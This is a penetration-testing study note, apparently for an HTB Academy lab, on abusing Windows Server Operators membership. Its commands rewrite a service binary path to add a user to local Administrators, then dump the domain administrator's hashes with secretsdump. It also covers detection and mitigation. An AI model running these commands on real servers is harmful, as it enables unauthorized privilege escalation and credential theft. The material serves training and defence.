```markdown
---
tags:
  - cpts
  - penetration-testing
  - server-operators-privilege-escalation
date: "2023-10-09"
status: complete
difficulty: advanced
---

# Server Operators Privilege Escalation

> **🎯 Objective:** Understand and exploit the privileges of the Server Operators group to escalate local administrator access on Windows servers.

---

## 📋 Overview

**Server Operators** is a built-in Windows group that allows members to administer Windows servers without Domain Admin privileges. This includes logging in locally to Domain Controllers and having full control over local services, enabling privilege escalation through service binary path modification.

### Key Concepts:
- **SeBackupPrivilege**: Backup files and directories
- **SeRestorePrivilege**: Restore files and directories
- **SERVICE_ALL_ACCESS**: Full control over local services

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
# Query service configuration
sc qc AppReadiness

# Check current administrators group
net localgroup Administrators
```

### Service-Specific Enumeration
```cmd
c:\Tools\PsService.exe security AppReadiness
```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Server Operators group has full control over local services | Immediate privilege escalation to SYSTEM | High |
| Service binary path can be modified to execute arbitrary commands | Local administrator access and potential domain compromise | Critical |

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Binary Path Modification
```cmd
# Modify service binary path to add user to local admins
sc config AppReadiness binPath= "cmd /c net localgroup Administrators server_adm /add"

# Start service (will fail but execute command)
sc start AppReadiness
```

### Attack Vector 2: Domain Controller Access
```bash
crackmapexec smb TARGET_IP -u server_adm -p 'HTB_@cademy_stdnt!'
secretsdump.py server_adm@TARGET_IP -just-dc-user administrator
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```cmd
# Verify local admin access
net localgroup Administrators

# Access flag as local administrator
type c:\Users\Administrator\Desktop\ServerOperators\flag.txt
```

### Persistence & Lateral Movement
```bash
crackmapexec smb TARGET_IP -u server_adm -p 'HTB_@cademy_stdnt!'
secretsdump.py server_adm@TARGET_IP -just-dc-user administrator
```

---

## 🗺️ Exam Mental Model

```text
Server Operators -> SERVICE_ALL_ACCESS -> Binary Path Modification -> Local Admin Access -> Domain Controller Compromise
```

> [!SUCCESS] Server Operators Rule of Thumb
> Exploit the `SERVICE_ALL_ACCESS` privilege to modify service binary paths for immediate local administrator access.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Service binary path modification | Monitor Event ID 7040, unexpected group modifications | Limit Server Operators membership, monitor service changes |
| Local admin access escalation | Logon events, failed service starts | Implement least-privilege principles |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. **Server Operators** provides full control over local services.
> 2. Binary path modification enables command execution as SYSTEM.
> 3. Local admin access leads to Domain Controller compromise.
> 4. SeBackupPrivilege and SeRestorePrivilege provide additional attack vectors.
> 5. High-impact group requiring careful access control.

---

## 🔗 Related Topics

- [[Windows Privileges]]
- [[Service Control Management]]
- [[Domain Controller Security]]

---

## 🧪 Practice

- [ ] HTB Room: ServerOperators
- [ ] CTF Challenge: Windows Privilege Escalation
- [ ] Reproduce exploit manually without tools
```